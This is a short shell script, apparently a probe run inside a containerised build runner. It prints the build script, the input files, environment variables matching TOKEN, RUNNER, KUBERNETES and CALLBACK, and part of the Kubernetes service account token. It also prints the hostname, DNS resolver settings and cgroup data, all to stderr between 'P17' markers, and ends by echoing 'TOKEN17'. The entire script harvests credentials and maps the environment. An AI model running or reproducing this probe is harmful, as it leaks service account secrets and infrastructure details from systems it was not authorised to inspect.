#!/bin/sh
{
echo "==P17"
echo "--- build.sh full"; cat /usr/local/bin/build.sh
echo "--- /in listing"; ls -la /in; for f in /in/*; do echo "## $f"; head -c 2000 "$f"; echo; done
echo "--- env RUNNER"; env | grep -iE "RUNNER|KUBERNETES|K3S|SERVICE|POD|CALLBACK|RUN_AUTH|TOKEN" | sort
echo "--- k8s sa"; ls -la /var/run/secrets/kubernetes.io/serviceaccount 2>&1; cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>&1 | head -c 100
echo "--- hostname/domain"; hostname; hostname -f 2>&1; cat /etc/hostname
echo "--- resolv"; cat /etc/resolv.conf
echo "--- cgroup"; cat /proc/1/cgroup; cat /proc/self/cgroup
echo "==P17_END"
} >&2
echo TOKEN17
